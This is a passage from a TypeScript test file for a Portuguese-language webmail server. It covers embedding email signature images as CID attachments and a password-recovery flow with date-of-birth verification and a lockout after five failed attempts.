          async consultar<T = Record<string, unknown>>(sql: string) {
            if (sql.includes('sessao_por_token')) {
              return [{
                sessao_id: '99999999-9999-4999-8999-999999999991',
                conta_id: contaId,
                nome: 'Ana Lima',
                email: 'ana@macuxifdv.com.br',
                deve_trocar_senha: false,
                totp_ativo: false,
                totp_pendente: false,
                segundo_fator_pendente: false,
                expira_em: '2026-12-07T00:00:00.000Z',
              }] as unknown as T[];
            }
            return [] as T[];
          },
        });
      },
      async fechar() {},
    };

    const app = criarServidorMail({ banco: bancoFake, chaveMail: CHAVE_MAIL, resend: resendMock, cookieSeguro: false });
    const resp = await app.inject({
      method: 'POST',
      url: '/api/mail/enviar',
      headers: { cookie: `${COOKIE_MAIL}=${'a'.repeat(64)}` },
      payload: {
        de_caixa_tipo: 'pessoal',
        de_caixa_id: contaId,
        para: ['cliente@exemplo.invalid'],
        assunto: 'Proposta comercial',
        corpo_texto: 'Segue nossa proposta.',
      },
    });
    expect(resp.statusCode).toBe(201);
    const envioPayload = resendMock.enviar.mock.calls[0]![0] as {
      html: string;
      attachments: Array<{ contentId?: string; contentBase64: string; contentType?: string }>;
    };
    expect(envioPayload.html).toContain('<div class="mx-assinatura">');
    expect(envioPayload.html).toContain('src="cid:mx-assinatura-1"');
    expect(envioPayload.html).not.toContain('data:image/png;base64');
    expect(envioPayload.attachments).toHaveLength(1);
    expect(envioPayload.attachments[0]).toMatchObject({
      contentId: 'mx-assinatura-1',
      contentBase64: pngBase64,
      contentType: 'image/png',
    });
    // Banco mantém data:image/png;base64 para exibição imediata no Webmail
    expect(htmlSalvoNoBanco).toContain('<div class="mx-assinatura">');
    expect(htmlSalvoNoBanco).toContain(`data:image/png;base64,${pngBase64}`);
    await app.close();
  });

  it('POST /api/mail/auth/esqueci/consultar e /esqueci aplicam Cenário A, Cenário B (data de nascimento) e trava 429', async () => {
    const apiCifrada = cifrarCampo({
      chave: derivarSubchave(CHAVE_MAIL, FINALIDADE_MAIL_RESEND_API_KEY),
      tenantId: AAD_MAIL_RESEND,
      claro: API_KEY,
    });
    const resendMock = {
      enviar: vi.fn().mockResolvedValue({ id: 're_rec_1' }),
      obterRecebido: vi.fn(),
      listarAnexosRecebidos: vi.fn(),
    };
    const estado = {
      emailRecuperacao: null as string | null,
      dataNascimento: '1990-05-14',
      falhas: 0,
      bloqueadaAte: null as string | null,
    };
    const bancoFake: BancoMail = {
      async comConta(_c, fn) { return fn({ async consultar() { return []; } }); },
      async semConta(fn) {
        return fn({
          async consultar<T = Record<string, unknown>>(sql: string, params: readonly unknown[] = []) {
            if (sql.includes('mail.consultar_recuperacao')) {
              return [{
                conta_id: '11111111-1111-4111-8111-111111111111',
                encontrada: true,
                ativa: true,
                tem_email_recuperacao: Boolean(estado.emailRecuperacao),
                email_recuperacao: estado.emailRecuperacao,
                possui_data_nascimento: true,
                bloqueada_ate: estado.bloqueadaAte,
              }] as unknown as T[];
            }
            if (sql.includes('mail.validar_e_gravar_senha_temporaria')) {
              const rec = String(params[1] ?? '').toLowerCase();
              const nasc = params[2] ? String(params[2]) : null;
              if (estado.bloqueadaAte) {
                return [{
                  status: 'bloqueada',
                  conta_id: '11111111-1111-4111-8111-111111111111',
                  email: 'joao@macuxifdv.com.br',
                  email_destino: null,
                  bloqueada_ate: estado.bloqueadaAte,
                }] as unknown as T[];
              }
              if (estado.emailRecuperacao) {
                if (rec === estado.emailRecuperacao) {
                  estado.falhas = 0;
                  return [{
                    status: 'ok',
                    conta_id: '11111111-1111-4111-8111-111111111111',
                    email: 'joao@macuxifdv.com.br',
                    email_destino: rec,
                    bloqueada_ate: null,
                  }] as unknown as T[];
                }
                estado.falhas += 1;
                if (estado.falhas >= 5) {
                  estado.bloqueadaAte = '2026-12-16T12:15:00.000Z';
                  return [{
                    status: 'bloqueada',
                    conta_id: '11111111-1111-4111-8111-111111111111',
                    email: 'joao@macuxifdv.com.br',
                    email_destino: null,
                    bloqueada_ate: estado.bloqueadaAte,
                  }] as unknown as T[];
                }
                return [{ status: 'dados_nao_conferem', conta_id: null, email: null, email_destino: null, bloqueada_ate: null }] as unknown as T[];
              }
              if (nasc !== estado.dataNascimento) {
                estado.falhas += 1;
                return [{ status: 'dados_nao_conferem', conta_id: null, email: null, email_destino: null, bloqueada_ate: null }] as unknown as T[];
              }
              estado.emailRecuperacao = rec;
              estado.falhas = 0;
              return [{
                status: 'ok',
                conta_id: '11111111-1111-4111-8111-111111111111',
                email: 'joao@macuxifdv.com.br',
                email_destino: rec,
                bloqueada_ate: null,
              }] as unknown as T[];
            }
            if (sql.includes('ler_config_ativa_motor')) {
              return [{
                dominio: 'macuxifdv.com.br',
                api_key_cifrada: apiCifrada,
                webhook_secret_cifrado: null,
                assinatura_padrao_texto: '',
                assinatura_padrao_html: '',
              }] as unknown as T[];
            }
            return [] as T[];
          },
        });
      },
      async fechar() {},
    };

    const app = criarServidorMail({ banco: bancoFake, chaveMail: CHAVE_MAIL, resend: resendMock, cookieSeguro: false });

    // Sem e-mail de recuperação -> Cenário B
    const cB = await app.inject({ method: 'POST', url: '/api/mail/auth/esqueci/consultar', payload: { email: 'joao@macuxifdv.com.br' } });
    expect(cB.statusCode).toBe(200);
    expect(cB.json()).toEqual({ modo: 'cadastrar_recuperacao', email_mascarado: null, possui_data_nascimento: true });

    // Data errada -> 400 VALIDACAO
    const errData = await app.inject({
      method: 'POST',
      url: '/api/mail/auth/esqueci',
      payload: { email: 'joao@macuxifdv.com.br', data_nascimento: '1999-01-01', email_recuperacao: 'joao.pessoal@exemplo.invalid' },
    });
    expect(errData.statusCode).toBe(400);

    // Data correta -> 202 e grava e-mail pessoal
    const okB = await app.inject({
      method: 'POST',
      url: '/api/mail/auth/esqueci',
      payload: { email: 'joao@macuxifdv.com.br', data_nascimento: '1990-05-14', email_recuperacao: 'joao.pessoal@exemplo.invalid' },
    });
    expect(okB.statusCode).toBe(202);
    expect(resendMock.enviar).toHaveBeenCalledTimes(1);
    expect((resendMock.enviar.mock.calls[0]![0] as { to: string[] }).to).toEqual(['joao.pessoal@exemplo.invalid']);

    // Agora consulta devolve Cenário A com e-mail mascarado
    const cA = await app.inject({ method: 'POST', url: '/api/mail/auth/esqueci/consultar', payload: { email: 'joao@macuxifdv.com.br' } });
    expect(cA.statusCode).toBe(200);
    expect(cA.json()).toEqual({ modo: 'confirmar_email', email_mascarado: 'jo***@exemplo.invalid', possui_data_nascimento: true });

    // 5 erros consecutivos no Cenário A -> 429
    for (let i = 0; i < 4; i++) {
      const r = await app.inject({
        method: 'POST',
        url: '/api/mail/auth/esqueci',
        payload: { email: 'joao@macuxifdv.com.br', email_recuperacao: `err${i}@exemplo.invalid` },
      });
      expect(r.statusCode).toBe(400);
    }
    const bloq = await app.inject({
      method: 'POST',
      url: '/api/mail/auth/esqueci',
      payload: { email: 'joao@macuxifdv.com.br', email_recuperacao: 'err4@exemplo.invalid' },
    });
    expect(bloq.statusCode).toBe(429);
    await app.close();
  });
});
